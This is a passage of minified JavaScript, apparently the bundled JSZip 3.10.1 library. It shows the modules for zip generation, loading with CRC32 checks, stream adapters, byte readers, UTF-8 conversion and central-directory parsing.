c.CENTRAL_DIRECTORY_END+"\0\0\0\0"+a(b,2)+a(b,2)+a(k,4)+a(x,4)+a(R.length,2)+R})(this.dirRecords.length,f,v,this.zipComment,this.encodeFileName);this.push({data:y,meta:{percent:100}})},p.prototype.prepareNextSource=function(){this.previous=this._sources.shift(),this.openedSource(this.previous.streamInfo),this.isPaused?this.previous.pause():this.previous.resume()},p.prototype.registerPrevious=function(v){this._sources.push(v);var m=this;return v.on("data",function(f){m.processChunk(f)}),v.on("end",function(){m.closedSource(m.previous.streamInfo),m._sources.length?m.prepareNextSource():m.end()}),v.on("error",function(f){m.error(f)}),this},p.prototype.resume=function(){return!!l.prototype.resume.call(this)&&(!this.previous&&this._sources.length?(this.prepareNextSource(),!0):this.previous||this._sources.length||this.generatedError?void 0:(this.end(),!0))},p.prototype.error=function(v){var m=this._sources;if(!l.prototype.error.call(this,v))return!1;for(var f=0;f<m.length;f++)try{m[f].error(v)}catch{}return!0},p.prototype.lock=function(){l.prototype.lock.call(this);for(var v=this._sources,m=0;m<v.length;m++)v[m].lock()},r.exports=p},{"../crc32":4,"../signature":23,"../stream/GenericWorker":28,"../utf8":31,"../utils":32}],9:[function(i,r,s){var a=i("../compressions"),o=i("./ZipFileWorker");s.generateWorker=function(n,l,u){var h=new o(l.streamFiles,u,l.platform,l.encodeFileName),c=0;try{n.forEach(function(p,v){c++;var m=(function(k,x){var z=k||x,C=a[z];if(!C)throw new Error(z+" is not a valid compression method !");return C})(v.options.compression,l.compression),f=v.options.compressionOptions||l.compressionOptions||{},y=v.dir,b=v.date;v._compressWorker(m,f).withStreamInfo("file",{name:p,dir:y,date:b,comment:v.comment||"",unixPermissions:v.unixPermissions,dosPermissions:v.dosPermissions}).pipe(h)}),h.entriesCount=c}catch(p){h.error(p)}return h}},{"../compressions":3,"./ZipFileWorker":8}],10:[function(i,r,s){function a(){if(!(this instanceof a))return new a;if(arguments.length)throw new Error("The constructor with parameters has been removed in JSZip 3.0, please check the upgrade guide.");this.files=Object.create(null),this.comment=null,this.root="",this.clone=function(){var o=new a;for(var n in this)typeof this[n]!="function"&&(o[n]=this[n]);return o}}(a.prototype=i("./object")).loadAsync=i("./load"),a.support=i("./support"),a.defaults=i("./defaults"),a.version="3.10.1",a.loadAsync=function(o,n){return new a().loadAsync(o,n)},a.external=i("./external"),r.exports=a},{"./defaults":5,"./external":6,"./load":11,"./object":15,"./support":30}],11:[function(i,r,s){var a=i("./utils"),o=i("./external"),n=i("./utf8"),l=i("./zipEntries"),u=i("./stream/Crc32Probe"),h=i("./nodejsUtils");function c(p){return new o.Promise(function(v,m){var f=p.decompressed.getContentWorker().pipe(new u);f.on("error",function(y){m(y)}).on("end",function(){f.streamInfo.crc32!==p.decompressed.crc32?m(new Error("Corrupted zip : CRC32 mismatch")):v()}).resume()})}r.exports=function(p,v){var m=this;return v=a.extend(v||{},{base64:!1,checkCRC32:!1,optimizedBinaryString:!1,createFolders:!1,decodeFileName:n.utf8decode}),h.isNode&&h.isStream(p)?o.Promise.reject(new Error("JSZip can't accept a stream when loading a zip file.")):a.prepareContent("the loaded zip file",p,!0,v.optimizedBinaryString,v.base64).then(function(f){var y=new l(v);return y.load(f),y}).then(function(f){var y=[o.Promise.resolve(f)],b=f.files;if(v.checkCRC32)for(var k=0;k<b.length;k++)y.push(c(b[k]));return o.Promise.all(y)}).then(function(f){for(var y=f.shift(),b=y.files,k=0;k<b.length;k++){var x=b[k],z=x.fileNameStr,C=a.resolve(x.fileNameStr);m.file(C,x.decompressed,{binary:!0,optimizedBinaryString:!0,date:x.date,dir:x.dir,comment:x.fileCommentStr.length?x.fileCommentStr:null,unixPermissions:x.unixPermissions,dosPermissions:x.dosPermissions,createFolders:v.createFolders}),x.dir||(m.file(C).unsafeOriginalName=z)}return y.zipComment.length&&(m.comment=y.zipComment),m})}},{"./external":6,"./nodejsUtils":14,"./stream/Crc32Probe":25,"./utf8":31,"./utils":32,"./zipEntries":33}],12:[function(i,r,s){var a=i("../utils"),o=i("../stream/GenericWorker");function n(l,u){o.call(this,"Nodejs stream input adapter for "+l),this._upstreamEnded=!1,this._bindStream(u)}a.inherits(n,o),n.prototype._bindStream=function(l){var u=this;(this._stream=l).pause(),l.on("data",function(h){u.push({data:h,meta:{percent:0}})}).on("error",function(h){u.isPaused?this.generatedError=h:u.error(h)}).on("end",function(){u.isPaused?u._upstreamEnded=!0:u.end()})},n.prototype.pause=function(){return!!o.prototype.pause.call(this)&&(this._stream.pause(),!0)},n.prototype.resume=function(){return!!o.prototype.resume.call(this)&&(this._upstreamEnded?this.end():this._stream.resume(),!0)},r.exports=n},{"../stream/GenericWorker":28,"../utils":32}],13:[function(i,r,s){var a=i("readable-stream").Readable;function o(n,l,u){a.call(this,l),this._helper=n;var h=this;n.on("data",function(c,p){h.push(c)||h._helper.pause(),u&&u(p)}).on("error",function(c){h.emit("error",c)}).on("end",function(){h.push(null)})}i("../utils").inherits(o,a),o.prototype._read=function(){this._helper.resume()},r.exports=o},{"../utils":32,"readable-stream":16}],14:[function(i,r,s){r.exports={isNode:typeof Buffer<"u",newBufferFrom:function(a,o){if(Buffer.from&&Buffer.from!==Uint8Array.from)return Buffer.from(a,o);if(typeof a=="number")throw new Error('The "data" argument must not be a number');return new Buffer(a,o)},allocBuffer:function(a){if(Buffer.alloc)return Buffer.alloc(a);var o=new Buffer(a);return o.fill(0),o},isBuffer:function(a){return Buffer.isBuffer(a)},isStream:function(a){return a&&typeof a.on=="function"&&typeof a.pause=="function"&&typeof a.resume=="function"}}},{}],15:[function(i,r,s){function a(C,R,O){var j,P=n.getTypeOf(R),H=n.extend(O||{},h);H.date=H.date||new Date,H.compression!==null&&(H.compression=H.compression.toUpperCase()),typeof H.unixPermissions=="string"&&(H.unixPermissions=parseInt(H.unixPermissions,8)),H.unixPermissions&&16384&H.unixPermissions&&(H.dir=!0),H.dosPermissions&&16&H.dosPermissions&&(H.dir=!0),H.dir&&(C=b(C)),H.createFolders&&(j=y(C))&&k.call(this,j,!0);var K=P==="string"&&H.binary===!1&&H.base64===!1;O&&O.binary!==void 0||(H.binary=!K),(R instanceof c&&R.uncompressedSize===0||H.dir||!R||R.length===0)&&(H.base64=!1,H.binary=!0,R="",H.compression="STORE",P="string");var E=null;E=R instanceof c||R instanceof l?R:m.isNode&&m.isStream(R)?new f(C,R):n.prepareContent(C,R,H.binary,H.optimizedBinaryString,H.base64);var $=new p(C,E,H);this.files[C]=$}var o=i("./utf8"),n=i("./utils"),l=i("./stream/GenericWorker"),u=i("./stream/StreamHelper"),h=i("./defaults"),c=i("./compressedObject"),p=i("./zipObject"),v=i("./generate"),m=i("./nodejsUtils"),f=i("./nodejs/NodejsStreamInputAdapter"),y=function(C){C.slice(-1)==="/"&&(C=C.substring(0,C.length-1));var R=C.lastIndexOf("/");return 0<R?C.substring(0,R):""},b=function(C){return C.slice(-1)!=="/"&&(C+="/"),C},k=function(C,R){return R=R!==void 0?R:h.createFolders,C=b(C),this.files[C]||a.call(this,C,null,{dir:!0,createFolders:R}),this.files[C]};function x(C){return Object.prototype.toString.call(C)==="[object RegExp]"}var z={load:function(){throw new Error("This method has been removed in JSZip 3.0, please check the upgrade guide.")},forEach:function(C){var R,O,j;for(R in this.files)j=this.files[R],(O=R.slice(this.root.length,R.length))&&R.slice(0,this.root.length)===this.root&&C(O,j)},filter:function(C){var R=[];return this.forEach(function(O,j){C(O,j)&&R.push(j)}),R},file:function(C,R,O){if(arguments.length!==1)return C=this.root+C,a.call(this,C,R,O),this;if(x(C)){var j=C;return this.filter(function(H,K){return!K.dir&&j.test(H)})}var P=this.files[this.root+C];return P&&!P.dir?P:null},folder:function(C){if(!C)return this;if(x(C))return this.filter(function(P,H){return H.dir&&C.test(P)});var R=this.root+C,O=k.call(this,R),j=this.clone();return j.root=O.name,j},remove:function(C){C=this.root+C;var R=this.files[C];if(R||(C.slice(-1)!=="/"&&(C+="/"),R=this.files[C]),R&&!R.dir)delete this.files[C];else for(var O=this.filter(function(P,H){return H.name.slice(0,C.length)===C}),j=0;j<O.length;j++)delete this.files[O[j].name];return this},generate:function(){throw new Error("This method has been removed in JSZip 3.0, please check the upgrade guide.")},generateInternalStream:function(C){var R,O={};try{if((O=n.extend(C||{},{streamFiles:!1,compression:"STORE",compressionOptions:null,type:"",platform:"DOS",comment:null,mimeType:"application/zip",encodeFileName:o.utf8encode})).type=O.type.toLowerCase(),O.compression=O.compression.toUpperCase(),O.type==="binarystring"&&(O.type="string"),!O.type)throw new Error("No output type specified.");n.checkSupport(O.type),O.platform!=="darwin"&&O.platform!=="freebsd"&&O.platform!=="linux"&&O.platform!=="sunos"||(O.platform="UNIX"),O.platform==="win32"&&(O.platform="DOS");var j=O.comment||this.comment||"";R=v.generateWorker(this,O,j)}catch(P){(R=new l("error")).error(P)}return new u(R,O.type||"string",O.mimeType)},generateAsync:function(C,R){return this.generateInternalStream(C).accumulate(R)},generateNodeStream:function(C,R){return(C=C||{}).type||(C.type="nodebuffer"),this.generateInternalStream(C).toNodejsStream(R)}};r.exports=z},{"./compressedObject":2,"./defaults":5,"./generate":9,"./nodejs/NodejsStreamInputAdapter":12,"./nodejsUtils":14,"./stream/GenericWorker":28,"./stream/StreamHelper":29,"./utf8":31,"./utils":32,"./zipObject":35}],16:[function(i,r,s){r.exports=i("stream")},{stream:void 0}],17:[function(i,r,s){var a=i("./DataReader");function o(n){a.call(this,n);for(var l=0;l<this.data.length;l++)n[l]=255&n[l]}i("../utils").inherits(o,a),o.prototype.byteAt=function(n){return this.data[this.zero+n]},o.prototype.lastIndexOfSignature=function(n){for(var l=n.charCodeAt(0),u=n.charCodeAt(1),h=n.charCodeAt(2),c=n.charCodeAt(3),p=this.length-4;0<=p;--p)if(this.data[p]===l&&this.data[p+1]===u&&this.data[p+2]===h&&this.data[p+3]===c)return p-this.zero;return-1},o.prototype.readAndCheckSignature=function(n){var l=n.charCodeAt(0),u=n.charCodeAt(1),h=n.charCodeAt(2),c=n.charCodeAt(3),p=this.readData(4);return l===p[0]&&u===p[1]&&h===p[2]&&c===p[3]},o.prototype.readData=function(n){if(this.checkOffset(n),n===0)return[];var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},r.exports=o},{"../utils":32,"./DataReader":18}],18:[function(i,r,s){var a=i("../utils");function o(n){this.data=n,this.length=n.length,this.index=0,this.zero=0}o.prototype={checkOffset:function(n){this.checkIndex(this.index+n)},checkIndex:function(n){if(this.length<this.zero+n||n<0)throw new Error("End of data reached (data length = "+this.length+", asked index = "+n+"). Corrupted zip ?")},setIndex:function(n){this.checkIndex(n),this.index=n},skip:function(n){this.setIndex(this.index+n)},byteAt:function(){},readInt:function(n){var l,u=0;for(this.checkOffset(n),l=this.index+n-1;l>=this.index;l--)u=(u<<8)+this.byteAt(l);return this.index+=n,u},readString:function(n){return a.transformTo("string",this.readData(n))},readData:function(){},lastIndexOfSignature:function(){},readAndCheckSignature:function(){},readDate:function(){var n=this.readInt(4);return new Date(Date.UTC(1980+(n>>25&127),(n>>21&15)-1,n>>16&31,n>>11&31,n>>5&63,(31&n)<<1))}},r.exports=o},{"../utils":32}],19:[function(i,r,s){var a=i("./Uint8ArrayReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.readData=function(n){this.checkOffset(n);var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},r.exports=o},{"../utils":32,"./Uint8ArrayReader":21}],20:[function(i,r,s){var a=i("./DataReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.byteAt=function(n){return this.data.charCodeAt(this.zero+n)},o.prototype.lastIndexOfSignature=function(n){return this.data.lastIndexOf(n)-this.zero},o.prototype.readAndCheckSignature=function(n){return n===this.readData(4)},o.prototype.readData=function(n){this.checkOffset(n);var l=this.data.slice(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},r.exports=o},{"../utils":32,"./DataReader":18}],21:[function(i,r,s){var a=i("./ArrayReader");function o(n){a.call(this,n)}i("../utils").inherits(o,a),o.prototype.readData=function(n){if(this.checkOffset(n),n===0)return new Uint8Array(0);var l=this.data.subarray(this.zero+this.index,this.zero+this.index+n);return this.index+=n,l},r.exports=o},{"../utils":32,"./ArrayReader":17}],22:[function(i,r,s){var a=i("../utils"),o=i("../support"),n=i("./ArrayReader"),l=i("./StringReader"),u=i("./NodeBufferReader"),h=i("./Uint8ArrayReader");r.exports=function(c){var p=a.getTypeOf(c);return a.checkSupport(p),p!=="string"||o.uint8array?p==="nodebuffer"?new u(c):o.uint8array?new h(a.transformTo("uint8array",c)):new n(a.transformTo("array",c)):new l(c)}},{"../support":30,"../utils":32,"./ArrayReader":17,"./NodeBufferReader":19,"./StringReader":20,"./Uint8ArrayReader":21}],23:[function(i,r,s){s.LOCAL_FILE_HEADER="PK",s.CENTRAL_FILE_HEADER="PK",s.CENTRAL_DIRECTORY_END="PK",s.ZIP64_CENTRAL_DIRECTORY_LOCATOR="PK\x07",s.ZIP64_CENTRAL_DIRECTORY_END="PK",s.DATA_DESCRIPTOR="PK\x07\b"},{}],24:[function(i,r,s){var a=i("./GenericWorker"),o=i("../utils");function n(l){a.call(this,"ConvertWorker to "+l),this.destType=l}o.inherits(n,a),n.prototype.processChunk=function(l){this.push({data:o.transformTo(this.destType,l.data),meta:l.meta})},r.exports=n},{"../utils":32,"./GenericWorker":28}],25:[function(i,r,s){var a=i("./GenericWorker"),o=i("../crc32");function n(){a.call(this,"Crc32Probe"),this.withStreamInfo("crc32",0)}i("../utils").inherits(n,a),n.prototype.processChunk=function(l){this.streamInfo.crc32=o(l.data,this.streamInfo.crc32||0),this.push(l)},r.exports=n},{"../crc32":4,"../utils":32,"./GenericWorker":28}],26:[function(i,r,s){var a=i("../utils"),o=i("./GenericWorker");function n(l){o.call(this,"DataLengthProbe for "+l),this.propName=l,this.withStreamInfo(l,0)}a.inherits(n,o),n.prototype.processChunk=function(l){if(l){var u=this.streamInfo[this.propName]||0;this.streamInfo[this.propName]=u+l.data.length}o.prototype.processChunk.call(this,l)},r.exports=n},{"../utils":32,"./GenericWorker":28}],27:[function(i,r,s){var a=i("../utils"),o=i("./GenericWorker");function n(l){o.call(this,"DataWorker");var u=this;this.dataIsReady=!1,this.index=0,this.max=0,this.data=null,this.type="",this._tickScheduled=!1,l.then(function(h){u.dataIsReady=!0,u.data=h,u.max=h&&h.length||0,u.type=a.getTypeOf(h),u.isPaused||u._tickAndRepeat()},function(h){u.error(h)})}a.inherits(n,o),n.prototype.cleanUp=function(){o.prototype.cleanUp.call(this),this.data=null},n.prototype.resume=function(){return!!o.prototype.resume.call(this)&&(!this._tickScheduled&&this.dataIsReady&&(this._tickScheduled=!0,a.delay(this._tickAndRepeat,[],this)),!0)},n.prototype._tickAndRepeat=function(){this._tickScheduled=!1,this.isPaused||this.isFinished||(this._tick(),this.isFinished||(a.delay(this._tickAndRepeat,[],this),this._tickScheduled=!0))},n.prototype._tick=function(){if(this.isPaused||this.isFinished)return!1;var l=null,u=Math.min(this.max,this.index+16384);if(this.index>=this.max)return this.end();switch(this.type){case"string":l=this.data.substring(this.index,u);break;case"uint8array":l=this.data.subarray(this.index,u);break;case"array":case"nodebuffer":l=this.data.slice(this.index,u)}return this.index=u,this.push({data:l,meta:{percent:this.max?this.index/this.max*100:0}})},r.exports=n},{"../utils":32,"./GenericWorker":28}],28:[function(i,r,s){function a(o){this.name=o||"default",this.streamInfo={},this.generatedError=null,this.extraStreamInfo={},this.isPaused=!0,this.isFinished=!1,this.isLocked=!1,this._listeners={data:[],end:[],error:[]},this.previous=null}a.prototype={push:function(o){this.emit("data",o)},end:function(){if(this.isFinished)return!1;this.flush();try{this.emit("end"),this.cleanUp(),this.isFinished=!0}catch(o){this.emit("error",o)}return!0},error:function(o){return!this.isFinished&&(this.isPaused?this.generatedError=o:(this.isFinished=!0,this.emit("error",o),this.previous&&this.previous.error(o),this.cleanUp()),!0)},on:function(o,n){return this._listeners[o].push(n),this},cleanUp:function(){this.streamInfo=this.generatedError=this.extraStreamInfo=null,this._listeners=[]},emit:function(o,n){if(this._listeners[o])for(var l=0;l<this._listeners[o].length;l++)this._listeners[o][l].call(this,n)},pipe:function(o){return o.registerPrevious(this)},registerPrevious:function(o){if(this.isLocked)throw new Error("The stream '"+this+"' has already been used.");this.streamInfo=o.streamInfo,this.mergeStreamInfo(),this.previous=o;var n=this;return o.on("data",function(l){n.processChunk(l)}),o.on("end",function(){n.end()}),o.on("error",function(l){n.error(l)}),this},pause:function(){return!this.isPaused&&!this.isFinished&&(this.isPaused=!0,this.previous&&this.previous.pause(),!0)},resume:function(){if(!this.isPaused||this.isFinished)return!1;var o=this.isPaused=!1;return this.generatedError&&(this.error(this.generatedError),o=!0),this.previous&&this.previous.resume(),!o},flush:function(){},processChunk:function(o){this.push(o)},withStreamInfo:function(o,n){return this.extraStreamInfo[o]=n,this.mergeStreamInfo(),this},mergeStreamInfo:function(){for(var o in this.extraStreamInfo)Object.prototype.hasOwnProperty.call(this.extraStreamInfo,o)&&(this.streamInfo[o]=this.extraStreamInfo[o])},lock:function(){if(this.isLocked)throw new Error("The stream '"+this+"' has already been used.");this.isLocked=!0,this.previous&&this.previous.lock()},toString:function(){var o="Worker "+this.name;return this.previous?this.previous+" -> "+o:o}},r.exports=a},{}],29:[function(i,r,s){var a=i("../utils"),o=i("./ConvertWorker"),n=i("./GenericWorker"),l=i("../base64"),u=i("../support"),h=i("../external"),c=null;if(u.nodestream)try{c=i("../nodejs/NodejsStreamOutputAdapter")}catch{}function p(m,f){return new h.Promise(function(y,b){var k=[],x=m._internalType,z=m._outputType,C=m._mimeType;m.on("data",function(R,O){k.push(R),f&&f(O)}).on("error",function(R){k=[],b(R)}).on("end",function(){try{var R=(function(O,j,P){switch(O){case"blob":return a.newBlob(a.transformTo("arraybuffer",j),P);case"base64":return l.encode(j);default:return a.transformTo(O,j)}})(z,(function(O,j){var P,H=0,K=null,E=0;for(P=0;P<j.length;P++)E+=j[P].length;switch(O){case"string":return j.join("");case"array":return Array.prototype.concat.apply([],j);case"uint8array":for(K=new Uint8Array(E),P=0;P<j.length;P++)K.set(j[P],H),H+=j[P].length;return K;case"nodebuffer":return Buffer.concat(j);default:throw new Error("concat : unsupported type '"+O+"'")}})(x,k),C);y(R)}catch(O){b(O)}k=[]}).resume()})}function v(m,f,y){var b=f;switch(f){case"blob":case"arraybuffer":b="uint8array";break;case"base64":b="string"}try{this._internalType=b,this._outputType=f,this._mimeType=y,a.checkSupport(b),this._worker=m.pipe(new o(b)),m.lock()}catch(k){this._worker=new n("error"),this._worker.error(k)}}v.prototype={accumulate:function(m){return p(this,m)},on:function(m,f){var y=this;return m==="data"?this._worker.on(m,function(b){f.call(y,b.data,b.meta)}):this._worker.on(m,function(){a.delay(f,arguments,y)}),this},resume:function(){return a.delay(this._worker.resume,[],this._worker),this},pause:function(){return this._worker.pause(),this},toNodejsStream:function(m){if(a.checkSupport("nodestream"),this._outputType!=="nodebuffer")throw new Error(this._outputType+" is not supported by this method");return new c(this,{objectMode:this._outputType!=="nodebuffer"},m)}},r.exports=v},{"../base64":1,"../external":6,"../nodejs/NodejsStreamOutputAdapter":13,"../support":30,"../utils":32,"./ConvertWorker":24,"./GenericWorker":28}],30:[function(i,r,s){if(s.base64=!0,s.array=!0,s.string=!0,s.arraybuffer=typeof ArrayBuffer<"u"&&typeof Uint8Array<"u",s.nodebuffer=typeof Buffer<"u",s.uint8array=typeof Uint8Array<"u",typeof ArrayBuffer>"u")s.blob=!1;else{var a=new ArrayBuffer(0);try{s.blob=new Blob([a],{type:"application/zip"}).size===0}catch{try{var o=new(self.BlobBuilder||self.WebKitBlobBuilder||self.MozBlobBuilder||self.MSBlobBuilder);o.append(a),s.blob=o.getBlob("application/zip").size===0}catch{s.blob=!1}}}try{s.nodestream=!!i("readable-stream").Readable}catch{s.nodestream=!1}},{"readable-stream":16}],31:[function(i,r,s){for(var a=i("./utils"),o=i("./support"),n=i("./nodejsUtils"),l=i("./stream/GenericWorker"),u=new Array(256),h=0;h<256;h++)u[h]=252<=h?6:248<=h?5:240<=h?4:224<=h?3:192<=h?2:1;u[254]=u[254]=1;function c(){l.call(this,"utf-8 decode"),this.leftOver=null}function p(){l.call(this,"utf-8 encode")}s.utf8encode=function(v){return o.nodebuffer?n.newBufferFrom(v,"utf-8"):(function(m){var f,y,b,k,x,z=m.length,C=0;for(k=0;k<z;k++)(64512&(y=m.charCodeAt(k)))==55296&&k+1<z&&(64512&(b=m.charCodeAt(k+1)))==56320&&(y=65536+(y-55296<<10)+(b-56320),k++),C+=y<128?1:y<2048?2:y<65536?3:4;for(f=o.uint8array?new Uint8Array(C):new Array(C),k=x=0;x<C;k++)(64512&(y=m.charCodeAt(k)))==55296&&k+1<z&&(64512&(b=m.charCodeAt(k+1)))==56320&&(y=65536+(y-55296<<10)+(b-56320),k++),y<128?f[x++]=y:(y<2048?f[x++]=192|y>>>6:(y<65536?f[x++]=224|y>>>12:(f[x++]=240|y>>>18,f[x++]=128|y>>>12&63),f[x++]=128|y>>>6&63),f[x++]=128|63&y);return f})(v)},s.utf8decode=function(v){return o.nodebuffer?a.transformTo("nodebuffer",v).toString("utf-8"):(function(m){var f,y,b,k,x=m.length,z=new Array(2*x);for(f=y=0;f<x;)if((b=m[f++])<128)z[y++]=b;else if(4<(k=u[b]))z[y++]=65533,f+=k-1;else{for(b&=k===2?31:k===3?15:7;1<k&&f<x;)b=b<<6|63&m[f++],k--;1<k?z[y++]=65533:b<65536?z[y++]=b:(b-=65536,z[y++]=55296|b>>10&1023,z[y++]=56320|1023&b)}return z.length!==y&&(z.subarray?z=z.subarray(0,y):z.length=y),a.applyFromCharCode(z)})(v=a.transformTo(o.uint8array?"uint8array":"array",v))},a.inherits(c,l),c.prototype.processChunk=function(v){var m=a.transformTo(o.uint8array?"uint8array":"array",v.data);if(this.leftOver&&this.leftOver.length){if(o.uint8array){var f=m;(m=new Uint8Array(f.length+this.leftOver.length)).set(this.leftOver,0),m.set(f,this.leftOver.length)}else m=this.leftOver.concat(m);this.leftOver=null}var y=(function(k,x){var z;for((x=x||k.length)>k.length&&(x=k.length),z=x-1;0<=z&&(192&k[z])==128;)z--;return z<0||z===0?x:z+u[k[z]]>x?z:x})(m),b=m;y!==m.length&&(o.uint8array?(b=m.subarray(0,y),this.leftOver=m.subarray(y,m.length)):(b=m.slice(0,y),this.leftOver=m.slice(y,m.length))),this.push({data:s.utf8decode(b),meta:v.meta})},c.prototype.flush=function(){this.leftOver&&this.leftOver.length&&(this.push({data:s.utf8decode(this.leftOver),meta:{}}),this.leftOver=null)},s.Utf8DecodeWorker=c,a.inherits(p,l),p.prototype.processChunk=function(v){this.push({data:s.utf8encode(v.data),meta:v.meta})},s.Utf8EncodeWorker=p},{"./nodejsUtils":14,"./stream/GenericWorker":28,"./support":30,"./utils":32}],32:[function(i,r,s){var a=i("./support"),o=i("./base64"),n=i("./nodejsUtils"),l=i("./external");function u(f){return f}function h(f,y){for(var b=0;b<f.length;++b)y[b]=255&f.charCodeAt(b);return y}i("setimmediate"),s.newBlob=function(f,y){s.checkSupport("blob");try{return new Blob([f],{type:y})}catch{try{var b=new(self.BlobBuilder||self.WebKitBlobBuilder||self.MozBlobBuilder||self.MSBlobBuilder);return b.append(f),b.getBlob(y)}catch{throw new Error("Bug : can't construct the Blob.")}}};var c={stringifyByChunk:function(f,y,b){var k=[],x=0,z=f.length;if(z<=b)return String.fromCharCode.apply(null,f);for(;x<z;)y==="array"||y==="nodebuffer"?k.push(String.fromCharCode.apply(null,f.slice(x,Math.min(x+b,z)))):k.push(String.fromCharCode.apply(null,f.subarray(x,Math.min(x+b,z)))),x+=b;return k.join("")},stringifyByChar:function(f){for(var y="",b=0;b<f.length;b++)y+=String.fromCharCode(f[b]);return y},applyCanBeUsed:{uint8array:(function(){try{return a.uint8array&&String.fromCharCode.apply(null,new Uint8Array(1)).length===1}catch{return!1}})(),nodebuffer:(function(){try{return a.nodebuffer&&String.fromCharCode.apply(null,n.allocBuffer(1)).length===1}catch{return!1}})()}};function p(f){var y=65536,b=s.getTypeOf(f),k=!0;if(b==="uint8array"?k=c.applyCanBeUsed.uint8array:b==="nodebuffer"&&(k=c.applyCanBeUsed.nodebuffer),k)for(;1<y;)try{return c.stringifyByChunk(f,b,y)}catch{y=Math.floor(y/2)}return c.stringifyByChar(f)}function v(f,y){for(var b=0;b<f.length;b++)y[b]=f[b];return y}s.applyFromCharCode=p;var m={};m.string={string:u,array:function(f){return h(f,new Array(f.length))},arraybuffer:function(f){return m.string.uint8array(f).buffer},uint8array:function(f){return h(f,new Uint8Array(f.length))},nodebuffer:function(f){return h(f,n.allocBuffer(f.length))}},m.array={string:p,array:u,arraybuffer:function(f){return new Uint8Array(f).buffer},uint8array:function(f){return new Uint8Array(f)},nodebuffer:function(f){return n.newBufferFrom(f)}},m.arraybuffer={string:function(f){return p(new Uint8Array(f))},array:function(f){return v(new Uint8Array(f),new Array(f.byteLength))},arraybuffer:u,uint8array:function(f){return new Uint8Array(f)},nodebuffer:function(f){return n.newBufferFrom(new Uint8Array(f))}},m.uint8array={string:p,array:function(f){return v(f,new Array(f.length))},arraybuffer:function(f){return f.buffer},uint8array:u,nodebuffer:function(f){return n.newBufferFrom(f)}},m.nodebuffer={string:p,array:function(f){return v(f,new Array(f.length))},arraybuffer:function(f){return m.nodebuffer.uint8array(f).buffer},uint8array:function(f){return v(f,new Uint8Array(f.length))},nodebuffer:u},s.transformTo=function(f,y){if(y=y||"",!f)return y;s.checkSupport(f);var b=s.getTypeOf(y);return m[b][f](y)},s.resolve=function(f){for(var y=f.split("/"),b=[],k=0;k<y.length;k++){var x=y[k];x==="."||x===""&&k!==0&&k!==y.length-1||(x===".."?b.pop():b.push(x))}return b.join("/")},s.getTypeOf=function(f){return typeof f=="string"?"string":Object.prototype.toString.call(f)==="[object Array]"?"array":a.nodebuffer&&n.isBuffer(f)?"nodebuffer":a.uint8array&&f instanceof Uint8Array?"uint8array":a.arraybuffer&&f instanceof ArrayBuffer?"arraybuffer":void 0},s.checkSupport=function(f){if(!a[f.toLowerCase()])throw new Error(f+" is not supported by this platform")},s.MAX_VALUE_16BITS=65535,s.MAX_VALUE_32BITS=-1,s.pretty=function(f){var y,b,k="";for(b=0;b<(f||"").length;b++)k+="\\x"+((y=f.charCodeAt(b))<16?"0":"")+y.toString(16).toUpperCase();return k},s.delay=function(f,y,b){setImmediate(function(){f.apply(b||null,y||[])})},s.inherits=function(f,y){function b(){}b.prototype=y.prototype,f.prototype=new b},s.extend=function(){var f,y,b={};for(f=0;f<arguments.length;f++)for(y in arguments[f])Object.prototype.hasOwnProperty.call(arguments[f],y)&&b[y]===void 0&&(b[y]=arguments[f][y]);return b},s.prepareContent=function(f,y,b,k,x){return l.Promise.resolve(y).then(function(z){return a.blob&&(z instanceof Blob||["[object File]","[object Blob]"].indexOf(Object.prototype.toString.call(z))!==-1)&&typeof FileReader<"u"?new l.Promise(function(C,R){var O=new FileReader;O.onload=function(j){C(j.target.result)},O.onerror=function(j){R(j.target.error)},O.readAsArrayBuffer(z)}):z}).then(function(z){var C=s.getTypeOf(z);return C?(C==="arraybuffer"?z=s.transformTo("uint8array",z):C==="string"&&(x?z=o.decode(z):b&&k!==!0&&(z=(function(R){return h(R,a.uint8array?new Uint8Array(R.length):new Array(R.length))})(z))),z):l.Promise.reject(new Error("Can't read the data of '"+f+"'. Is it in a supported JavaScript type (String, Blob, ArrayBuffer, etc) ?"))})}},{"./base64":1,"./external":6,"./nodejsUtils":14,"./support":30,setimmediate:54}],33:[function(i,r,s){var a=i("./reader/readerFor"),o=i("./utils"),n=i("./signature"),l=i("./zipEntry"),u=i("./support");function h(c){this.files=[],this.loadOptions=c}h.prototype={checkSignature:function(c){if(!this.reader.readAndCheckSignature(c)){this.reader.index-=4;var p=this.reader.readString(4);throw new Error("Corrupted zip or bug: unexpected signature ("+o.pretty(p)+", expected "+o.pretty(c)+")")}},isSignature:function(c,p){var v=this.reader.index;this.reader.setIndex(c);var m=this.reader.readString(4)===p;return this.reader.setIndex(v),m},readBlockEndOfCentral:function(){this.diskNumber=this.reader.readInt(2),this.diskWithCentralDirStart=this.reader.readInt(2),this.centralDirRecordsOnThisDisk=this.reader.readInt(2),this.centralDirRecords=this.reader.readInt(2),this.centralDirSize=this.reader.readInt(4),this.centralDirOffset=this.reader.readInt(4),this.zipCommentLength=this.reader.readInt(2);var c=this.reader.readData(this.zipCommentLength),p=u.uint8array?"uint8array":"array",v=o.transformTo(p,c);this.zipComment=this.loadOptions.decodeFileName(v)},readBlockZip64EndOfCentral:function(){this.zip64EndOfCentralSize=this.reader.readInt(8),this.reader.skip(4),this.diskNumber=this.reader.readInt(4),this.diskWithCentralDirStart=this.reader.readInt(4),this.centralDirRecordsOnThisDisk=this.reader.readInt(8),this.centralDirRecords=this.reader.readInt(8),this.centralDirSize=this.reader.readInt(8),this.centralDirOffset=this.reader.readInt(8),this.zip64ExtensibleData={};for(var c,p,v,m=this.zip64EndOfCentralSize-44;0<m;)c=this.reader.readInt(2),p=this.reader.readInt(4),v=this.reader.readData(p),this.zip64ExtensibleData[c]={id:c,length:p,value:v}},readBlockZip64EndOfCentralLocator:function(){if(this.diskWithZip64CentralDirStart=this.reader.readInt(4),this.relativeOffsetEndOfZip64CentralDir=this.reader.readInt(8),this.disksCount=this.reader.readInt(4),1<this.disksCount)throw new Error("Multi-volumes zip are not supported")},readLocalFiles:function(){var 